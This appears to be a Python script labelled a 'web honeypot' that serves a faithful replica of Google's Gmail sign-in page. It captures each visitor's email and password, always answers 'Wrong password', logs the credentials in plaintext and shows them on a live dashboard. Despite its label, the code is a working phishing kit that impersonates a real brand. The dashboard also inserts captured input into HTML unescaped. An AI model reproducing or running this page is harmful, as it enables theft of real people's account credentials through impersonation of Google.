"""
honeypot_web.py - Web Honeypot with Live Dashboard
Creates two servers:
  - Port 8080: Fake login page (the trap)
  - Port 8081: Live monitoring dashboard

Usage: python honeypot_web.py
Then open:
  Trap page  → http://localhost:8080
  Dashboard  → http://localhost:8081
"""

from http.server import HTTPServer, BaseHTTPRequestHandler
import json, datetime, threading, urllib.parse, os
from pathlib import Path

LOG_DIR = Path("honeypot_logs")
LOG_DIR.mkdir(exist_ok=True)
LOG_FILE = LOG_DIR / f"web_honeypot_{datetime.date.today():%Y%m%d}.json"

events = []          # in-memory list for dashboard
events_lock = threading.Lock()


def log_event(event_type, ip, data=None):
    entry = {
        "timestamp": datetime.datetime.now().isoformat(),
        "type": event_type,
        "ip": ip,
        "data": data or {},
    }
    with events_lock:
        events.append(entry)
    with open(LOG_FILE, "a") as f:
        json.dump(entry, f)
        f.write("\n")
    print(f"  [LOG] {event_type} from {ip} | {data}")
    return entry


# ── Fake Login Page (port 8080) — Google Sign-In replica ──────
FAKE_LOGIN_HTML = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Sign in - Google Accounts</title>
<style>
  @import url('https://fonts.googleapis.com/css2?family=Google+Sans:wght@400;500&family=Roboto:wght@400;500&display=swap');
  *, *::before, *::after { box-sizing: border-box; margin: 0; padding: 0; }
  body {
    font-family: 'Google Sans', 'Roboto', sans-serif;
    background: #f1f3f4;
    min-height: 100vh;
    display: flex;
    flex-direction: column;
    align-items: center;
    justify-content: center;
  }

  /* ── Card ── */
  .card {
    background: #fff;
    border-radius: 28px;
    padding: 48px 40px 36px;
    width: 448px;
    box-shadow: 0 2px 6px rgba(0,0,0,0.12);
    animation: fadeIn .25s ease;
  }
  @keyframes fadeIn { from{opacity:0;transform:translateY(8px)} to{opacity:1;transform:none} }

  /* ── Google logo SVG ── */
  .g-logo { display:block; margin: 0 0 24px 0; width: 75px; height: 24px; }

  /* ── Headings ── */
  h1 { font-size: 24px; font-weight: 400; color: #202124; margin-bottom: 8px; }
  .subtitle { font-size: 15px; color: #202124; margin-bottom: 32px; }
  .subtitle span { color: #202124; }

  /* ── Email field (step 1) ── */
  .field-wrap { position: relative; margin-bottom: 8px; }
  .field-wrap input {
    width: 100%;
    height: 56px;
    border: 1px solid #dadce0;
    border-radius: 4px;
    padding: 16px 14px 0;
    font-size: 16px;
    font-family: inherit;
    color: #202124;
    outline: none;
    background: transparent;
    transition: border-color .15s;
    caret-color: #1a73e8;
  }
  .field-wrap input:focus { border-color: #1a73e8; border-width: 2px; }
  .field-wrap label {
    position: absolute;
    left: 14px; top: 50%;
    transform: translateY(-50%);
    font-size: 16px;
    color: #80868b;
    pointer-events: none;
    transition: all .15s ease;
    background: #fff;
    padding: 0 2px;
  }
  .field-wrap input:focus + label,
  .field-wrap input:not(:placeholder-shown) + label {
    top: 0px; font-size: 12px; color: #1a73e8;
  }
  .field-wrap input:not(:focus):not(:placeholder-shown) + label { color: #80868b; }

  /* error state */
  .field-wrap.error input { border-color: #d93025; border-width: 2px; }
  .field-wrap.error input:focus + label,
  .field-wrap.error input:not(:placeholder-shown) + label { color: #d93025; }

  .helper { font-size: 12px; color: #80868b; margin: 4px 0 16px 14px; }
  .error-msg { font-size: 12px; color: #d93025; margin: 4px 0 16px 14px; display:none; }

  /* ── Links ── */
  .forgot { font-size: 14px; color: #1a73e8; text-decoration: none; display:inline-block; margin-bottom: 32px; }
  .forgot:hover { text-decoration: underline; }

  /* ── Guest mode text ── */
  .guest-note { font-size: 14px; color: #202124; margin-bottom: 28px; line-height: 1.5; }
  .guest-note a { color: #1a73e8; text-decoration: none; }
  .guest-note a:hover { text-decoration: underline; }

  /* ── Buttons row ── */
  .btn-row { display: flex; justify-content: space-between; align-items: center; }
  .btn-create {
    font-family: inherit; font-size: 14px; font-weight: 500;
    color: #1a73e8; background: none; border: none;
    padding: 10px 8px; border-radius: 4px; cursor: pointer;
    transition: background .15s;
  }
  .btn-create:hover { background: rgba(26,115,232,.06); }
  .btn-next {
    font-family: inherit; font-size: 14px; font-weight: 500;
    color: #fff; background: #1a73e8;
    border: none; border-radius: 4px;
    padding: 10px 24px; cursor: pointer;
    transition: background .15s, box-shadow .15s;
    box-shadow: 0 1px 2px rgba(0,0,0,.2);
  }
  .btn-next:hover { background: #1765cc; box-shadow: 0 2px 6px rgba(0,0,0,.2); }
  .btn-next:active { background: #1558b0; }

  /* ── Step 2 (password) ── */
  #step2 { display: none; }
  .email-display {
    display: flex; align-items: center; gap: 8px;
    border: 1px solid #dadce0; border-radius: 20px;
    padding: 6px 12px 6px 8px; width: fit-content;
    margin-bottom: 24px; cursor: pointer;
    font-size: 14px; color: #202124;
  }
  .email-display:hover { background: #f8f9fa; }
  .avatar {
    width: 24px; height: 24px; border-radius: 50%;
    background: #1a73e8; color: #fff;
    font-size: 12px; font-weight: 500;
    display: flex; align-items: center; justify-content: center;
  }
  .arrow-down { font-size: 10px; color: #5f6368; margin-left: 2px; }

  /* ── Footer ── */
  .footer {
    display: flex; justify-content: space-between; align-items: center;
    margin-top: 28px; font-size: 12px; color: #80868b; flex-wrap: wrap; gap: 8px;
  }
  .footer select {
    font-size: 12px; color: #80868b; border: none; background: none;
    cursor: pointer; font-family: inherit;
  }
  .footer-links { display: flex; gap: 16px; }
  .footer-links a { color: #80868b; text-decoration: none; }
  .footer-links a:hover { text-decoration: underline; }
</style>
</head>
<body>
<div class="card">

  <!-- Google G logo SVG -->
  <svg class="g-logo" viewBox="0 0 75 24" xmlns="http://www.w3.org/2000/svg">
    <path d="M29.64 12.2c0-.63-.06-1.25-.16-1.84H15.5v3.48h7.92c-.34 1.84-1.38 3.4-2.94 4.44v3.69h4.76c2.78-2.56 4.4-6.33 4.4-9.77z" fill="#4285F4"/>
    <path d="M15.5 24c3.97 0 7.3-1.32 9.73-3.56l-4.76-3.69c-1.32.88-3 1.4-4.97 1.4-3.82 0-7.06-2.58-8.22-6.05H2.36v3.81C4.78 21.3 9.78 24 15.5 24z" fill="#34A853"/>
    <path d="M7.28 12.1c-.3-.88-.47-1.82-.47-2.78s.17-1.9.47-2.78V4.73H2.36A11.97 11.97 0 0 0 .5 9.32c0 1.93.46 3.75 1.86 5.41l4.92-2.63z" fill="#FBBC05"/>
    <path d="M15.5 4.79c2.15 0 4.08.74 5.6 2.19l4.2-4.2C22.79 1.19 19.46 0 15.5 0 9.78 0 4.78 2.7 2.36 6.73l4.92 2.63C8.44 6.89 11.68 4.79 15.5 4.79z" fill="#EA4335"/>
  </svg>

  <!-- Step 1: Email -->
  <div id="step1">
    <h1>Sign in</h1>
    <p class="subtitle">to continue to Gmail</p>

    <div class="field-wrap" id="emailWrap">
      <input type="email" id="emailInput" placeholder=" " autocomplete="off">
      <label for="emailInput">Email or phone</label>
    </div>
    <div class="error-msg" id="emailErr">Enter a valid email or phone number</div>
    <div class="helper" id="emailHelper">&nbsp;</div>

    <a href="#" class="forgot">Forgot email?</a>

    <p class="guest-note">
      Not your computer? Use Guest mode to sign in privately.
      <a href="#">Learn more about using Guest mode</a>
    </p>

    <div class="btn-row">
      <button class="btn-create" type="button">Create account</button>
      <button class="btn-next" id="nextBtn" type="button">Next</button>
    </div>
  </div>

  <!-- Step 2: Password -->
  <div id="step2">
    <h1>Welcome</h1>

    <div class="email-display" id="emailDisplay" onclick="goBack()">
      <div class="avatar" id="avatarLetter">?</div>
      <span id="emailShown"></span>
      <span class="arrow-down">▾</span>
    </div>

    <div class="field-wrap" id="passWrap">
      <input type="password" id="passInput" placeholder=" " autocomplete="off">
      <label for="passInput">Enter your password</label>
    </div>
    <div class="error-msg" id="passErr">Wrong password. Try again or click Forgot password to reset it.</div>

    <a href="#" class="forgot">Forgot password?</a>

    <div class="btn-row" style="margin-top:32px">
      <button class="btn-create" type="button" onclick="goBack()">Back</button>
      <button class="btn-next" id="signInBtn" type="button">Next</button>
    </div>
  </div>

  <!-- Footer -->
  <div class="footer">
    <select><option>English (United States)</option></select>
    <div class="footer-links">
      <a href="#">Help</a>
      <a href="#">Privacy</a>
      <a href="#">Terms</a>
    </div>
  </div>
</div>

<script>
  let capturedEmail = '';

  // Track page visit
  fetch('/track', {
    method:'POST', headers:{'Content-Type':'application/json'},
    body: JSON.stringify({type:'page_visit', ua: navigator.userAgent, referrer: document.referrer})
  });

  // Step 1 → Step 2
  document.getElementById('nextBtn').addEventListener('click', () => {
    const email = document.getElementById('emailInput').value.trim();
    if (!email) {
      document.getElementById('emailWrap').classList.add('error');
      document.getElementById('emailErr').style.display = 'block';
      document.getElementById('emailHelper').style.display = 'none';
      return;
    }
    capturedEmail = email;

    // Log email entry
    fetch('/track', {
      method:'POST', headers:{'Content-Type':'application/json'},
      body: JSON.stringify({type:'email_entered', email: email})
    });

    // Show step 2
    document.getElementById('step1').style.display = 'none';
    document.getElementById('step2').style.display = 'block';
    document.getElementById('emailShown').textContent = email;
    document.getElementById('avatarLetter').textContent = email[0].toUpperCase();
    document.getElementById('passInput').focus();
  });

  // Allow Enter on email field
  document.getElementById('emailInput').addEventListener('keydown', e => {
    if (e.key === 'Enter') document.getElementById('nextBtn').click();
  });

  // Step 2 — Sign In
  document.getElementById('signInBtn').addEventListener('click', async () => {
    const pass = document.getElementById('passInput').value;
    if (!pass) {
      document.getElementById('passWrap').classList.add('error');
      document.getElementById('passErr').style.display = 'block';
      return;
    }

    // 🍯 Log the credentials
    await fetch('/track', {
      method:'POST', headers:{'Content-Type':'application/json'},
      body: JSON.stringify({type:'login_attempt', username: capturedEmail, password: pass})
    });

    // Show "wrong password"
    document.getElementById('passWrap').classList.add('error');
    document.getElementById('passErr').style.display = 'block';
    document.getElementById('passInput').value = '';
    document.getElementById('passInput').focus();
  });

  // Allow Enter on password field
  document.getElementById('passInput').addEventListener('keydown', e => {
    if (e.key === 'Enter') document.getElementById('signInBtn').click();
  });

  function goBack() {
    document.getElementById('step2').style.display = 'none';
    document.getElementById('step1').style.display = 'block';
    document.getElementById('emailWrap').classList.remove('error');
    document.getElementById('emailErr').style.display = 'none';
  }

  // Clear error on typing
  document.getElementById('emailInput').addEventListener('input', () => {
    document.getElementById('emailWrap').classList.remove('error');
    document.getElementById('emailErr').style.display = 'none';
  });
  document.getElementById('passInput').addEventListener('input', () => {
    document.getElementById('passWrap').classList.remove('error');
    document.getElementById('passErr').style.display = 'none';
  });
</script>
</body>
</html>"""


# ── Dashboard Page (port 8081) ─────────────────────────────────
DASHBOARD_HTML = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>🍯 Honeypot Dashboard</title>
<style>
  @import url('https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@400;600&family=Syne:wght@400;700&display=swap');
  *, *::before, *::after { box-sizing: border-box; margin: 0; padding: 0; }
  :root {
    --bg: #0d0d0d; --panel: #141414; --border: #222;
    --green: #00ff88; --yellow: #ffd93d; --red: #ff4757;
    --blue: #48dbfb; --text: #e0e0e0; --muted: #555;
  }
  body { font-family: 'JetBrains Mono', monospace; background: var(--bg); color: var(--text); min-height: 100vh; padding: 24px; }
  h1 { font-family: 'Syne', sans-serif; font-size: 20px; color: var(--green); margin-bottom: 4px; }
  .subtitle { color: var(--muted); font-size: 11px; margin-bottom: 24px; }
  .stats { display: grid; grid-template-columns: repeat(auto-fit, minmax(160px, 1fr)); gap: 12px; margin-bottom: 24px; }
  .stat { background: var(--panel); border: 1px solid var(--border); border-radius: 6px; padding: 16px; }
  .stat-val { font-size: 28px; font-weight: 600; color: var(--green); }
  .stat-label { font-size: 10px; color: var(--muted); text-transform: uppercase; letter-spacing: 0.1em; margin-top: 4px; }
  .stat.yellow .stat-val { color: var(--yellow); }
  .stat.red .stat-val    { color: var(--red); }
  .stat.blue .stat-val   { color: var(--blue); }
  .panel { background: var(--panel); border: 1px solid var(--border); border-radius: 6px; margin-bottom: 16px; }
  .panel-header { padding: 12px 16px; border-bottom: 1px solid var(--border); font-size: 11px; text-transform: uppercase; letter-spacing: 0.12em; color: var(--muted); display:flex; justify-content:space-between; align-items:center; }
  .panel-header span { color: var(--green); font-size: 10px; }
  .event-list { max-height: 400px; overflow-y: auto; }
  .event { padding: 10px 16px; border-bottom: 1px solid #1a1a1a; font-size: 12px; display: flex; gap: 12px; align-items: flex-start; animation: slideIn 0.3s ease; }
  @keyframes slideIn { from { opacity:0; transform:translateX(-8px); } to { opacity:1; transform:translateX(0); } }
  .event:last-child { border-bottom: none; }
  .badge { font-size: 10px; padding: 2px 8px; border-radius: 20px; white-space: nowrap; flex-shrink: 0; font-weight: 600; }
  .badge.login  { background: rgba(255,71,87,0.15); color: var(--red); border: 1px solid rgba(255,71,87,0.3); }
  .badge.visit  { background: rgba(72,219,251,0.1);  color: var(--blue); border: 1px solid rgba(72,219,251,0.2); }
  .event-time { color: var(--muted); font-size: 10px; white-space: nowrap; }
  .event-body { flex: 1; }
  .event-ip   { color: var(--yellow); }
  .event-data { color: var(--muted); font-size: 11px; margin-top: 2px; word-break: break-all; }
  .cred { color: var(--red); font-weight: 600; }
  .empty { padding: 32px; text-align: center; color: var(--muted); font-size: 12px; }
  .pulse { display: inline-block; width: 8px; height: 8px; border-radius: 50%; background: var(--green); animation: pulse 1.5s infinite; margin-right: 6px; }
  @keyframes pulse { 0%,100%{opacity:1;} 50%{opacity:0.3;} }
  ::-webkit-scrollbar { width: 4px; } ::-webkit-scrollbar-track { background: var(--bg); } ::-webkit-scrollbar-thumb { background: var(--border); }
</style>
</head>
<body>
<h1>🍯 Honeypot Monitor</h1>
<div class="subtitle"><span class="pulse"></span>Live feed · Auto-refreshes every 3 seconds · Trap running on <a href="http://localhost:8080" target="_blank" style="color:#ffd93d">localhost:8080</a></div>

<div class="stats">
  <div class="stat">        <div class="stat-val" id="s-total">0</div><div class="stat-label">Total Events</div></div>
  <div class="stat red">   <div class="stat-val" id="s-logins">0</div><div class="stat-label">Login Attempts</div></div>
  <div class="stat blue">  <div class="stat-val" id="s-visits">0</div><div class="stat-label">Page Visits</div></div>
  <div class="stat yellow"><div class="stat-val" id="s-ips">0</div>   <div class="stat-label">Unique IPs</div></div>
</div>

<div class="panel">
  <div class="panel-header">Live Event Feed <span id="last-update">–</span></div>
  <div class="event-list" id="feed"><div class="empty">Waiting for activity… Open <a href="http://localhost:8080" target="_blank" style="color:#ffd93d">localhost:8080</a> to trigger the trap.</div></div>
</div>

<script>
async function refresh() {
  try {
    const r = await fetch('/api/events');
    const data = await r.json();
    const evts = data.events || [];

    document.getElementById('s-total').textContent  = evts.length;
    document.getElementById('s-logins').textContent = evts.filter(e=>e.type==='login_attempt').length;
    document.getElementById('s-visits').textContent = evts.filter(e=>e.type==='page_visit').length;
    const ips = new Set(evts.map(e=>e.ip));
    document.getElementById('s-ips').textContent = ips.size;
    document.getElementById('last-update').textContent = 'Updated ' + new Date().toLocaleTimeString();

    const feed = document.getElementById('feed');
    if (evts.length === 0) return;

    feed.innerHTML = [...evts].reverse().map(e => {
      const time = new Date(e.timestamp).toLocaleTimeString();
      const isLogin = e.type === 'login_attempt';
      const badge = isLogin
        ? '<span class="badge login">🔑 LOGIN ATTEMPT</span>'
        : '<span class="badge visit">👁 PAGE VISIT</span>';
      let body = `<div class="event-ip">${e.ip}</div>`;
      if (isLogin) {
        body += `<div class="event-data">Username: <span class="cred">${e.data.username||'–'}</span> &nbsp; Password: <span class="cred">${e.data.password||'–'}</span></div>`;
      } else {
        const ua = (e.data.ua||'').substring(0,80);
        body += `<div class="event-data">UA: ${ua}</div>`;
      }
      return `<div class="event"><span class="event-time">${time}</span>${badge}<div class="event-body">${body}</div></div>`;
    }).join('');
  } catch(err) { console.error(err); }
}
refresh();
setInterval(refresh, 3000);
</script>
</body>
</html>"""


# ── HTTP Handler for Trap (port 8080) ─────────────────────────
class TrapHandler(BaseHTTPRequestHandler):
    def log_message(self, *a): pass   # silence default logs

    def do_GET(self):
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.end_headers()
        self.wfile.write(FAKE_LOGIN_HTML.encode())

    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        body   = self.rfile.read(length)
        ip     = self.client_address[0]
        try:
            payload = json.loads(body)
            log_event(payload.get("type", "unknown"), ip, payload)
        except Exception:
            log_event("raw_post", ip, {"raw": body.decode("utf-8","ignore")})
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.end_headers()
        self.wfile.write(b'{"ok":true}')


# ── HTTP Handler for Dashboard (port 8081) ────────────────────
class DashHandler(BaseHTTPRequestHandler):
    def log_message(self, *a): pass

    def do_GET(self):
        if self.path == "/api/events":
            with events_lock:
                data = json.dumps({"events": events})
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(data.encode())
        else:
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.end_headers()
            self.wfile.write(DASHBOARD_HTML.encode())


# ── Main ───────────────────────────────────────────────────────
if __name__ == "__main__":
    trap_server  = HTTPServer(("0.0.0.0", 8080), TrapHandler)
    dash_server  = HTTPServer(("0.0.0.0", 8081), DashHandler)

    print("\n╔══════════════════════════════════════════╗")
    print("║     🍯  WEB HONEYPOT RUNNING              ║")
    print("╠══════════════════════════════════════════╣")
    print("║  Trap page  →  http://localhost:8080      ║")
    print("║  Dashboard  →  http://localhost:8081      ║")
    print("╚══════════════════════════════════════════╝")
    print(f"\n  Logging to: {LOG_FILE}")
    print("  Press Ctrl+C to stop.\n")

    threading.Thread(target=trap_server.serve_forever,  daemon=True).start()
    threading.Thread(target=dash_server.serve_forever,  daemon=True).start()

    try:
        import time
        while True: time.sleep(1)
    except KeyboardInterrupt:
        print("\n\n  [*] Shutting down. Goodbye!")